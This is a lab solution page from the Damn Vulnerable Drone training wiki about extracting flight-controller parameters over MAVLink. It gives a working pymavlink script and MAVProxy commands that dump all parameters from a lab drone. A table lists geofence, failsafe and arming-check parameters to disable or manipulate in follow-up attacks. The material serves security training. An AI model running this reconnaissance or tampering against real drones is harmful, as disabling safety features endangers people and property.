# Parameter Extraction

**Category:** Exfiltration

**Tagline:** *Extracting flight controller parameters via MAVLink or MAVFTP for reconnaissance or offline tampering.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Parameter-Extraction)

---

## Description

The flight controller stores all its runtime configuration in a parameter table, including failsafe triggers, flight mode settings, sensor calibration, geofence data, and more. These parameters can be exfiltrated via MAVLink messages or via file download (e.g., MAVFTP) without needing to modify or control the drone's flight behavior.

This attack allows an adversary to perform detailed offline analysis of how the drone is configured — and use this intel to craft precise follow-up exploits (e.g., override RTL behavior, disable geofence, mislead operators).

---

## Resources

- [MAVLink PARAM_REQUEST_LIST](https://mavlink.io/en/messages/common.html#PARAM_REQUEST_LIST)
- [MAVLink PARAM_VALUE](https://mavlink.io/en/messages/common.html#PARAM_VALUE)
- [MAVProxy](https://github.com/ArduPilot/MAVProxy)
- [ArduPilot Parameters Reference](https://ardupilot.org/copter/docs/parameters.html)

---

## Solution Guide

### Approach 1: Passive Parameter Capture

If you're already eavesdropping on a telemetry link (e.g., using Wireshark), listen for `PARAM_VALUE` messages. These are broadcast in response to parameter requests by a GCS.

### Approach 2: Active Parameter Pull via pymavlink

```python
from pymavlink import mavutil
import csv

def extract_parameters(target_ip, target_port):
    mav = mavutil.mavlink_connection(f'tcp:{target_ip}:{target_port}')
    mav.wait_heartbeat()
    print(f"Connected to system {mav.target_system}")

    # Request all parameters
    mav.mav.param_request_list_send(mav.target_system, mav.target_component)
    print("Requesting all parameters...")

    params = {}
    while True:
        msg = mav.recv_match(type='PARAM_VALUE', blocking=True, timeout=3)
        if msg is None:
            break
        param_id = msg.param_id.strip('\x00')
        params[param_id] = msg.param_value
        print(f"  {param_id} = {msg.param_value}")

    # Save to CSV
    with open('drone_params.csv', 'w', newline='') as f:
        writer = csv.writer(f)
        writer.writerow(['Parameter', 'Value'])
        for k, v in sorted(params.items()):
            writer.writerow([k, v])

    print(f"\nExtracted {len(params)} parameters → drone_params.csv")
    return params

extract_parameters('10.13.0.3', 5760)
```

### Approach 3: Via MAVProxy

```bash
mavproxy.py --master=tcp:10.13.0.3:5760
> param fetch
> param save drone_params.parm
```

### High-Value Parameters to Analyze

| Parameter | Description | Attack Relevance |
|-----------|-------------|------------------|
| `FENCE_ENABLE` | Geofence on/off | Disable to bypass |
| `FENCE_ALT_MAX` | Max altitude | Modify to exceed |
| `RTL_ALT` | RTL altitude | Manipulate return |
| `FS_THR_ENABLE` | Throttle failsafe | Disable failsafe |
| `ARMING_CHECK` | Arming checks | Disable for forced arm |
| `GPS_TYPE` | GPS type | Find injection vector |
